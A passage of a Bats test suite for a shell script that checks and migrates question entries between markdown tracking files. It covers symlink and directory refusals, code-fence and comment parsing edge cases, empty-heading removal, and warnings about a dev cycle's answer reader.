    run bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [[ "$output" != *"⚠"* ]] || { echo "$output"; return 1; }
    before="$(cat "$QUESTIONS_LIVE" "$w" "$l" | sha256sum)"
    run bash "$QS" migrate
    [ "$status" -eq 0 ]
    [[ "$output" == *"migrated 0 entries"* ]]
    [ "$(cat "$QUESTIONS_LIVE" "$w" "$l" | sha256sum)" = "$before" ]
}

parse_ids() { grep -ao '^### Q-[0-9]*' "$1" | sed 's/^### //' | paste -sd' '; }

@test "migrate refuses to write through a symlinked watching.md" {
    local victim="$BATS_TEST_TMPDIR/victim"
    echo original > "$victim"
    ln -s "$victim" "$BATS_TEST_TMPDIR/watching.md"
    run --separate-stderr bash "$QS" migrate
    [ "$status" -ne 0 ]
    [[ "$stderr" == *"is a symlink"* ]]
    [ "$(cat "$victim")" = original ]
    grep -aq '### Q-003' "$QUESTIONS_LIVE"
}

@test "migrate refuses a directory at the listing path, and resumes an interrupted run" {
    add_dated Q-004 agent OPEN 2026-10-30
    mkdir "$BATS_TEST_TMPDIR/roadmap-from-questions.md"
    run --separate-stderr bash "$QS" migrate
    [ "$status" -ne 0 ] && [[ "$stderr" == *"is not a regular file"* ]] || { echo "$stderr"; return 1; }
    grep -aq '### Q-004' "$QUESTIONS_LIVE"
    rmdir "$BATS_TEST_TMPDIR/roadmap-from-questions.md"
    cp "$QUESTIONS_LIVE" "$BATS_TEST_TMPDIR/before.md"
    bash "$QS" migrate
    cp "$BATS_TEST_TMPDIR/before.md" "$QUESTIONS_LIVE"  # as if killed before the removal
    bash "$QS" migrate
    run bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [ "$(grep -ac '^### Q-004' "$BATS_TEST_TMPDIR/roadmap-from-questions.md")" -eq 1 ]
    [ "$(grep -ac '^### Q-003' "$BATS_TEST_TMPDIR/watching.md")" -eq 1 ]
}

# --- check: an entry outside ## Open (brief 2026-11-20-questions-check-section) ---
# behemoth-arsenal F-001: a migration left route headings in questions.md, owner
# entries were appended under them, and check passed.

@test "check refuses an owner entry opened on the cutoff under a stale heading or above every heading, naming both" {
    printf '\n## Watched conditions\n' >> "$QUESTIONS_LIVE"
    add_dated Q-009 'you: judgment' OPEN 2026-10-30
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"✗ Q-009 in questions.md: sits under '## Watched conditions', not under ## Open — move it there"* ]] \
        || { echo "$stderr"; return 1; }
    [[ "$stderr" != *"Q-001 in questions.md"* ]] || { echo "$stderr"; return 1; }

    setup
    sed -i '1a\
\
### Q-009 · on-top\
**Needs:** you: fyi · **Opened:** 2026-11-02 · **Status:** OPEN' "$QUESTIONS_LIVE"
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"✗ Q-009 in questions.md: sits above every ## heading, not under ## Open"* ]] || { echo "$stderr"; return 1; }
}

@test "check only warns about an owner entry under a stale heading opened before the cutoff" {
    printf '\n## Watched conditions\n' >> "$QUESTIONS_LIVE"
    add_dated Q-009 'you: judgment' OPEN 2026-10-29
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$stderr"; return 1; }
    [[ "$stderr" == *"⚠ Q-009 in questions.md: sits under '## Watched conditions', not under ## Open — move it there (opened before 2026-10-30, so not refused)"* ]] \
        || { echo "$stderr"; return 1; }
}

@test "check reads sections outside code fences: a fenced entry is not placed, a fenced ## line opens no section" {
    printf '\n## Watched conditions\n\n```md\n### Q-009 · fenced-example\n**Needs:** you: judgment · **Opened:** 2026-11-02 · **Status:** OPEN\n```\n' >> "$QUESTIONS_LIVE"
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] && [[ "$stderr" != *"Q-009"* ]] || { echo "$stderr"; return 1; }
    sed -i '/^```/d' "$QUESTIONS_LIVE"   # the same entry unfenced is refused
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"✗ Q-009 in questions.md: sits under '## Watched conditions'"* ]] || { echo "$stderr"; return 1; }

    setup
    printf '\n~~~\n## Not a heading\n~~~\n' >> "$QUESTIONS_LIVE"
    add_dated Q-009 'you: judgment' OPEN 2026-11-02
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$stderr"; return 1; }
    sed -i '/^~~~$/d' "$QUESTIONS_LIVE"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"✗ Q-009 in questions.md: sits under '## Not a heading'"* ]] || { echo "$stderr"; return 1; }
}

@test "check names an entry it cannot place, after a fence that never closes or a line the fence reader refuses" {
    printf '\n```\nnever closed\n' >> "$QUESTIONS_LIVE"
    add_dated Q-009 'you: judgment' OPEN 2026-11-02
    add_dated Q-010 'you: judgment' OPEN 2026-10-01
    bash "$QS" index
    local n; n="$(grep -an '^```$' "$QUESTIONS_LIVE" | cut -d: -f1)"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"✗ Q-009 in questions.md: not placed in a section, so where it sits is unchecked: the code fence opened at line $n is never closed"* ]] \
        || { echo "$stderr"; return 1; }
    [[ "$stderr" == *"⚠ Q-010 in questions.md: not placed in a section"*"(opened before 2026-10-30, so not refused)"* ]] || { echo "$stderr"; return 1; }

    sed -i 's/^```$/  ```/' "$QUESTIONS_LIVE"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"✗ Q-009 in questions.md: not placed in a section, so where it sits is unchecked: line $n is a fence-like line that is not a plain column-0 fence"* ]] \
        || { echo "$stderr"; return 1; }
}

@test "a fenced example in watching.md is not judged against ## Closed" {
    make_watching
    sed -i '/^## Open$/a\
\
```\
### Q-010 · closed-example\
**Needs:** trigger · **Opened:** 2026-10-30 · **Status:** ANSWERED\
```' "$BATS_TEST_TMPDIR/watching.md"
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$stderr"; return 1; }
    sed -i '/^```$/d' "$BATS_TEST_TMPDIR/watching.md"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"Q-010 is ANSWERED (closed) but sits above watching.md's ## Closed"* ]] || { echo "$stderr"; return 1; }
}

@test "check refuses a watch it cannot place in watching.md whatever its Opened date (review 2026-11-20 amber 1)" {
    make_watching
    printf -- '\n- note:\n  ```\n  x\n  ```\n' >> "$BATS_TEST_TMPDIR/watching.md"
    add_dated Q-010 deferred OPEN 2026-10-01 "$BATS_TEST_TMPDIR/watching.md"
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"✗ Q-010 in watching.md: not placed in a section, so whether it sits under ## Closed is unchecked: line "*" is a fence-like line"* ]] \
        || { echo "$stderr"; return 1; }
    sed -i 's/^  ```$/```/' "$BATS_TEST_TMPDIR/watching.md"   # a plain fence: placed, and under ## Closed while OPEN
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"Q-010 is OPEN but sits under watching.md's ## Closed"* && "$stderr" != *"not placed"* ]] || { echo "$stderr"; return 1; }
}

@test "check and migrate refuse without the dev cycle's fence reader beside them" {
    mkdir -p "$BATS_TEST_TMPDIR/bare"
    cp "$QS" "$BATS_TEST_TMPDIR/bare/questions.sh"
    local before; before="$(sha256sum < "$QUESTIONS_LIVE")"
    for sub in check migrate; do
        run --separate-stderr bash "$BATS_TEST_TMPDIR/bare/questions.sh" "$sub"
        [ "$status" -eq 1 ] && [[ "$stderr" == *"$sub needs $BATS_TEST_TMPDIR/bare/lib/dev-cycle-read.sh (its FENCE_AWK finds the code fences)"* ]] \
            || { echo "$sub: $stderr"; return 1; }
        [[ "$output" != *"✓"* ]] || { echo "$sub: $output"; return 1; }
    done
    [ "$(sha256sum < "$QUESTIONS_LIVE")" = "$before" ]
}

@test "migrate drops a route heading it empties and keeps Index, Open, a fenced line and any heading with something under it" {
    printf '\n## Deferred\n' >> "$QUESTIONS_LIVE"
    add_dated Q-004 deferred OPEN 2026-10-30
    printf '\n## Watched conditions\n' >> "$QUESTIONS_LIVE"
    add_dated Q-005 trigger OPEN 2026-10-30
    add_dated Q-006 'you: judgment' OPEN 2026-10-28
    printf '\n## Agent work\n\n```\n## Fenced\n```\n\nKept: prose under a heading is never dropped.\n' >> "$QUESTIONS_LIVE"
    add_dated Q-007 agent OPEN 2026-10-30
    printf '\n## Trailing\n' >> "$QUESTIONS_LIVE"
    add_dated Q-008 trigger OPEN 2026-10-30
    bash "$QS" index
    run bash "$QS" migrate
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [[ "$output" == *"removed the empty heading '## Deferred'"* && "$output" == *"removed the empty heading '## Trailing'"* ]] || { echo "$output"; return 1; }
    [ "$(grep -a '^## ' "$QUESTIONS_LIVE" | paste -sd'|')" = '## Index|## Open|## Watched conditions|## Agent work|## Fenced' ] \
        || { grep -a '^## ' "$QUESTIONS_LIVE"; return 1; }
    grep -aqx 'Kept: prose under a heading is never dropped.' "$QUESTIONS_LIVE"
    [ "$(parse_ids "$QUESTIONS_LIVE")" = "Q-001 Q-006" ]
    # The owner entry left under the kept heading is still named, and only warned (opened before the cutoff).
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] && [[ "$stderr" == *"⚠ Q-006 in questions.md: sits under '## Watched conditions'"* ]] || { echo "$stderr"; return 1; }
    local before; before="$(sha256sum < "$QUESTIONS_LIVE")"
    run bash "$QS" migrate
    [ "$status" -eq 0 ] && [[ "$output" != *"removed"* ]] && [ "$(sha256sum < "$QUESTIONS_LIVE")" = "$before" ] || { echo "$output"; return 1; }
}

@test "migrate keeps ## Open when it empties it" {
    sed -i '/^### Q-001/,/^- \*\*Interim/d' "$QUESTIONS_LIVE"
    bash "$QS" index
    run bash "$QS" migrate
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [ "$(grep -a '^## ' "$QUESTIONS_LIVE" | paste -sd'|')" = '## Index|## Open' ] || { cat "$QUESTIONS_LIVE"; return 1; }
    [[ "$output" != *"removed"* ]]
}

# --- Review 2026-11-26 (docs/reviews/code-review-rubric-2026-11-26-questions-feedback-guard-review-fix-loop.md) ---
# The "amber 1" in a title above is round 1 of the 2026-11-20 review, recorded
# in docs/working/research-2026-11-20-questions-check-section.md (no rubric file).

@test "migrate refuses, before any write, an entry it would split at a heading line inside a code fence" {
    # R2: the entry readers end an entry at any `## ` line, so half of Q-004
    # moved, and the heading drop then deleted the first line left behind.
    printf '\n## Deferred\n' >> "$QUESTIONS_LIVE"
    add_dated Q-004 deferred OPEN 2026-10-30
    printf '\n```md\n## Section A\n\n## Section B\nbody B\n```\n' >> "$QUESTIONS_LIVE"
    add_dated Q-005 'you: judgment' OPEN 2026-11-02
    bash "$QS" index
    local before n; before="$(sha256sum < "$QUESTIONS_LIVE")"
    n="$(grep -an '^## Section A$' "$QUESTIONS_LIVE" | cut -d: -f1)"
    run --separate-stderr bash "$QS" migrate
    [ "$status" -eq 1 ] || { echo "$output $stderr"; return 1; }
    [[ "$stderr" == *"migrate would split Q-004: line $n of $QUESTIONS_LIVE is a heading line inside a code fence"* ]] || { echo "$stderr"; return 1; }
    [ "$(sha256sum < "$QUESTIONS_LIVE")" = "$before" ]
    [ ! -e "$BATS_TEST_TMPDIR/watching.md" ]

    # A fenced example of a watch is no entry to move either.
    setup
    bash "$QS" migrate >/dev/null   # Q-003 moves out, so the example follows an owner entry
    printf '\n```md\n### Q-009 · fenced-example\n**Needs:** deferred · **Opened:** 2026-11-02 · **Status:** OPEN\n```\n' >> "$QUESTIONS_LIVE"
    before="$(sha256sum < "$QUESTIONS_LIVE")"
    run --separate-stderr bash "$QS" migrate
    [ "$status" -eq 1 ] && [[ "$stderr" == *"migrate would split Q-009"* ]] || { echo "$output $stderr"; return 1; }
    [ "$(sha256sum < "$QUESTIONS_LIVE")" = "$before" ]

    # A fenced heading line in an entry that stays is no reason to refuse.
    setup
    add_dated Q-005 'you: judgment' OPEN 2026-11-02
    printf '\n```md\n## Section A\n```\n' >> "$QUESTIONS_LIVE"
    run bash "$QS" migrate
    [ "$status" -eq 0 ] && [[ "$output" == *"moved Q-003"* ]] || { echo "$output"; return 1; }
    grep -aqx '## Section A' "$QUESTIONS_LIVE"
}

# refuses_move ID WORDS: migrate exits 1 naming ID and WORDS, and writes nothing.
refuses_move() {
    local before; before="$(sha256sum < "$QUESTIONS_LIVE")"
    rm -f "$BATS_TEST_TMPDIR/watching.md"
    run --separate-stderr bash "$QS" migrate
    [ "$status" -eq 1 ] && [[ "$stderr" == *"$1"*"$2"*"Nothing written"* ]] || { echo "want '$1' and '$2': $output $stderr"; return 1; }
    [ "$(sha256sum < "$QUESTIONS_LIVE")" = "$before" ] && [ ! -e "$BATS_TEST_TMPDIR/watching.md" ]
}

@test "migrate refuses an entry to move that holds, or comes after, a line the fence reader refuses" {
    # Review passes 2 and 3, R4 and R6: the refusal first counted nothing after
    # such a line, then followed fences and comments with a reader of its own,
    # and each time a shape got through and half an entry moved. It now asks
    # the lib's fence reader alone, which reads nothing after a line it refuses.
    local body
    # Such a line in an entry that stays, above the entry to move.
    for body in $'- see:\n  ```\n  x\n  ```' $'<!-- a note\nthat spans -->' $'  ```\nindented, in no list\n  ```'; do
        setup
        bash "$QS" migrate >/dev/null   # Q-003 moves out
        add_dated Q-005 'you: judgment' OPEN 2026-11-02
        printf '\n%s\n' "$body" >> "$QUESTIONS_LIVE"
        add_dated Q-004 deferred OPEN 2026-10-30
        printf '\n```md\n## Section A\nbody A\n```\ntail of Q-004\n' >> "$QUESTIONS_LIVE"
        refuses_move "migrate will not move Q-004: line " "the fence reader reads nothing after such a line" || { echo "shape: $body"; return 1; }
    done

    # Such a line inside the entry to move: the four shapes pass 3 found, a
    # list-item fence, and a carriage return inside a line.
    for body in $'<!--\n```\n-->\n```\n-->\n## Section A\ntail\n```' \
                $'<!-- a\nb --> <!-- c\n## Section A\n-->\ntail' \
                $'```md\n  ```\n```\n## Section A\n```\ntail' \
                $'- see:\n  ```\n  x\n  ```' \
                $'a carriage\rreturn\n```md\n## Section A\n```'; do
        setup
        bash "$QS" migrate >/dev/null
        add_dated Q-004 deferred OPEN 2026-10-30
        printf '\n%s\n' "$body" >> "$QUESTIONS_LIVE"
        refuses_move "migrate will not move Q-004: line " "so where Q-004 starts or ends cannot be told" || { echo "shape: $body"; return 1; }
    done

    # An entry that starts inside a comment nobody closed, or a fence nobody closed.
    setup
    bash "$QS" migrate >/dev/null
    printf '\n<!-- parked\n' >> "$QUESTIONS_LIVE"
    add_dated Q-004 deferred OPEN 2026-10-30
    refuses_move "migrate will not move Q-004: line " "opens an HTML comment"
    setup
    bash "$QS" migrate >/dev/null
    printf '\n```\nnever closed\n' >> "$QUESTIONS_LIVE"
    add_dated Q-004 deferred OPEN 2026-10-30
    refuses_move "migrate would split Q-004: line " "is a heading line inside a code fence"

    # A fenced example heading cuts short the entry to move that holds it.
    setup
    bash "$QS" migrate >/dev/null
    add_dated Q-004 deferred OPEN 2026-10-30
    printf '\n```md\n### Q-009 · fenced-example\n**Needs:** you: judgment · **Opened:** 2026-11-02 · **Status:** OPEN\n```\ntail of Q-004\n' >> "$QUESTIONS_LIVE"
    refuses_move "migrate would split Q-004: line " "is a heading line inside a code fence"

    # An entry to move that lies wholly above such a line still moves.
    setup
    bash "$QS" migrate >/dev/null
    add_dated Q-004 deferred OPEN 2026-10-30
    add_dated Q-005 'you: judgment' OPEN 2026-11-02
    printf '\n- see:\n  ```\n  x\n  ```\n' >> "$QUESTIONS_LIVE"
    run bash "$QS" migrate
    [ "$status" -eq 0 ] && [[ "$output" == *"moved Q-004"* ]] || { echo "$output"; return 1; }
}

@test "migrate keeps an empty heading above a ## line the fence reader refuses" {
    # The heading drop's fence test on the line that would end an empty
    # section: a refused line is content, also when it looks like a heading.
    bash "$QS" migrate >/dev/null
    printf '\n## Empty\n\n## Odd\rheading\n' >> "$QUESTIONS_LIVE"
    run bash "$QS" migrate
    [ "$status" -eq 0 ] && [[ "$output" != *"removed"* ]] || { echo "$output"; return 1; }
    grep -aqx '## Empty' "$QUESTIONS_LIVE"
}

@test "migrate names each owner entry it leaves outside ## Open" {
    printf '\n## Watched conditions\n' >> "$QUESTIONS_LIVE"
    add_dated Q-006 'you: judgment' OPEN 2026-11-02
    sed -i '1a\
\
### Q-009 · on-top\
**Needs:** you: fyi · **Opened:** 2026-11-02 · **Status:** OPEN' "$QUESTIONS_LIVE"
    run bash "$QS" migrate
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [[ "$output" == *"! Q-006 is not under ## Open (it sits under '## Watched conditions'): move it there by hand; check names it until then"* ]] || { echo "$output"; return 1; }
    [[ "$output" == *"! Q-009 is not under ## Open (it sits above every ## heading)"* ]] || { echo "$output"; return 1; }
    [[ "$output" != *"! Q-001"* ]] || { echo "$output"; return 1; }
}

@test "migrate keeps a ## line that ends a fence nobody closed, and check does not place an example in a closed fence" {
    # The two fence rules no other case can fail: a `## ` line that is the
    # last line of an unclosed fence is not a heading to drop, and an example
    # heading in a fence that closed is forgotten before a later fence opens.
    bash "$QS" migrate >/dev/null   # Q-003 moves out: nothing left to move
    printf '\n```md\n### Q-009 · fenced-example\n**Needs:** you: judgment · **Opened:** 2026-11-02 · **Status:** OPEN\n```\n' >> "$QUESTIONS_LIVE"
    printf '\n```\n## Tail\n' >> "$QUESTIONS_LIVE"
    run bash "$QS" migrate
    [ "$status" -eq 0 ] && [[ "$output" != *"removed"* ]] || { echo "$output"; return 1; }
    [ "$(tail -n 1 "$QUESTIONS_LIVE")" = '## Tail' ]
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] && [[ "$stderr" != *"Q-009"* ]] || { echo "$stderr"; return 1; }
}

@test "check says so when its section reader fails, and does not pass the file" {
    # An awk that fails on the section reader's program only (it alone holds pend[).
    mkdir -p "$BATS_TEST_TMPDIR/bin"
    printf '%s\n' '#!/bin/bash' 'for a in "$@"; do [[ "$a" == *"pend["* ]] && exit 2; done' \
        "exec $(command -v awk) \"\$@\"" > "$BATS_TEST_TMPDIR/bin/awk"
    chmod +x "$BATS_TEST_TMPDIR/bin/awk"
    bash "$QS" index
    PATH="$BATS_TEST_TMPDIR/bin:$PATH" run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] || { echo "$stderr"; return 1; }
    [[ "$stderr" == *"✗ questions.md: its sections could not be read, so where each entry sits is unchecked"* ]] || { echo "$stderr"; return 1; }
}

@test "check warns, without refusing, about a live file the dev cycle's answer reader reads no entry of" {
    # A8: an unclosed fence, a line the fence reader refuses, or a question
    # heading inside a fence, with every entry still placed: check passed in
    # silence, and the dev cycle's --check-answer skips every answer in the file.
    bash "$QS" migrate >/dev/null
    printf '\n```\nnever closed\n' >> "$QUESTIONS_LIVE"
    local n; n="$(grep -an '^```$' "$QUESTIONS_LIVE" | cut -d: -f1)"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$stderr"; return 1; }
    [[ "$stderr" == *"⚠ questions.md: the code fence opened at line $n is never closed; while the default branch's copy of this file is like this, the dev cycle reads no answer (scripts/dev-cycle.sh --check-answer)"* ]] || { echo "$stderr"; return 1; }

    sed -i 's/^```$/  ```/' "$QUESTIONS_LIVE"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] && [[ "$stderr" == *"⚠ questions.md: line $n is a fence-like line that is not a plain column-0 fence; while the default branch's copy"* ]] || { echo "$stderr"; return 1; }

    setup
    bash "$QS" migrate >/dev/null
    printf '\n```md\n### Q-009 · fenced-example\n**Needs:** you: judgment · **Opened:** 2026-11-02 · **Status:** OPEN\n```\n' >> "$QUESTIONS_LIVE"
    bash "$QS" index
    n="$(grep -an '^### Q-009' "$QUESTIONS_LIVE" | cut -d: -f1)"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] && [[ "$stderr" == *"⚠ questions.md: line $n is a question heading inside a code fence; while the default branch's copy"* ]] || { echo "$stderr"; return 1; }

    # The archive is read by the same reader, and stops the live file's answers too.
    setup
    bash "$QS" migrate >/dev/null
    printf '\n```\nnever closed\n' >> "$QUESTIONS_ARCHIVE"
    n="$(grep -an '^```$' "$QUESTIONS_ARCHIVE" | cut -d: -f1)"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] && [[ "$stderr" == *"⚠ questions-archive.md: the code fence opened at line $n is never closed; while the default branch's copy"* ]] || { echo "$stderr"; return 1; }

    # A file the reader reads whole draws no such line.
    setup
    bash "$QS" migrate >/dev/null
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] && [[ "$stderr" != *"reads no answer"* ]] || { echo "$stderr"; return 1; }
}

# The rule lives in the global instructions; the skill points at it by name, and
# the build-loop prompt names it and adds a short summary of its own, for agents
# that lack that file (brief 2026-11-06-owner-entry-gloss-rule). A rename of the bullet
# must not leave a pointer dangling, and the final message keeps its own pointer.
@test "the Gloss every reference rule is defined once and all three pointers name it" {
    local rule='Gloss every reference'
    [ "$(grep -c -- "^- \*\*$rule\.\*\*" "$REPO_ROOT/global-instructions/CLAUDE.md")" -eq 1 ]
    grep -qF -- "\"$rule\" rule" "$REPO_ROOT/skills/dev-cycle/SKILL.md"
    grep -qF -- "\"$rule\" rule" "$REPO_ROOT/scripts/build-loop.sh"
    grep -qF -- "**Final message**, then wait. Gloss every reference in it" "$REPO_ROOT/skills/dev-cycle/SKILL.md"
}
